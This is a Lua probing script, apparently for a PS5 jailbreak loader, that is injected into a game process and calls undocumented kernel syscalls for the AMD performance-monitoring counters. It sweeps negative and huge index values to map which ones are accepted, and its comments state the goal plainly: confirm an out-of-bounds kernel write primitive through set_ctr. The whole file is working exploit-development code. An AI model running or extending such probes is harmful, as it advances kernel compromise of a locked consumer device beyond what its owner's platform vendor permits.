-- opmc (AMD PMU) reachability + INDEX-BOUND map via the READ path (non-destructive).
-- remote_lua_loader, PS5 Slim 14.00, game process. Run: python3 send_lua.py 192.168.48.93 9026 opmc_reach.lua
--
-- WHY: static audit says opmc is ungated on the own-tid path and set_ctr writes *(td+1016)+8*idx+400 with
-- idx possibly incl -1. get_ctr READS the same slot, so mapping which idx values get_ctr ACCEPTS (ret=0) vs
-- rejects (EINVAL) tells us the exact bound the WRITE path (set_ctr) would also pass -- WITHOUT writing anything.
-- If idx=-1 (or >5, or huge) is accepted, set_ctr at that idx is an OOB kernel write primitive. Reads only here.
--
-- ONLY calls: opmc_enable (benign self-enable), opmc_get_ctr, opmc_get_hw. NO set_*; NO write.

syscall.resolve({
  getpid = 20,
  opmc_enable = 0x233, opmc_get_ctr = 0x237, opmc_get_hw = 0x272,
})

local function num(x) if type(x) == "number" then return x end return x:tonumber() end
local function errstr() if get_error_string then return tostring(get_error_string()) end return "?" end
local function zero(p, n) for i = 0, n - 1, 8 do memory.write_qword(p + i, 0) end end

local function report(tag, ret)
  print(string.format("[OPMC] %-22s ret=%-7d err=%s", tag, ret, errstr()))
  return ret
end

function main()
  print("[OPMC] pid=" .. num(syscall.getpid()) .. " fw=" .. tostring(FW_VERSION))
  local buf = memory.alloc(0x40)

  -- reachability: benign self-enable (arg0=0 -> own proc per static trace)
  report("enable(0)", num(syscall.opmc_enable(0)))

  -- INDEX-BOUND MAP via get_ctr(sel=0, idx, out). Signed idx -> probe boundary + OOB candidates.
  local idxs = { 0, 1, 5, 6, 7, -1, -2, -8, 0x7fffffff, 0xffffffff }
  for _, idx in ipairs(idxs) do
    zero(buf, 0x10)
    local r = num(syscall.opmc_get_ctr(0, idx, buf))
    print(string.format("[OPMC] get_ctr idx=%-11d ret=%-7d err=%-28s val=%016x",
      idx, r, errstr(), num(memory.read_qword(buf))))
  end

  -- get_hw reachability (read the HW config block)
  zero(buf, 0x40)
  local r = report("get_hw(0,0,buf)", num(syscall.opmc_get_hw(0, 0, buf)))
  if r == 0 then
    print(string.format("[OPMC]   hw[0..0x18] = %016x %016x %016x %016x",
      num(memory.read_qword(buf)), num(memory.read_qword(buf+8)),
      num(memory.read_qword(buf+16)), num(memory.read_qword(buf+24))))
  end

  print("[OPMC] DONE. If get_ctr accepts idx=-1/-2/>5/huge (ret=0), set_ctr at that idx = OOB kernel write.")
end

main()
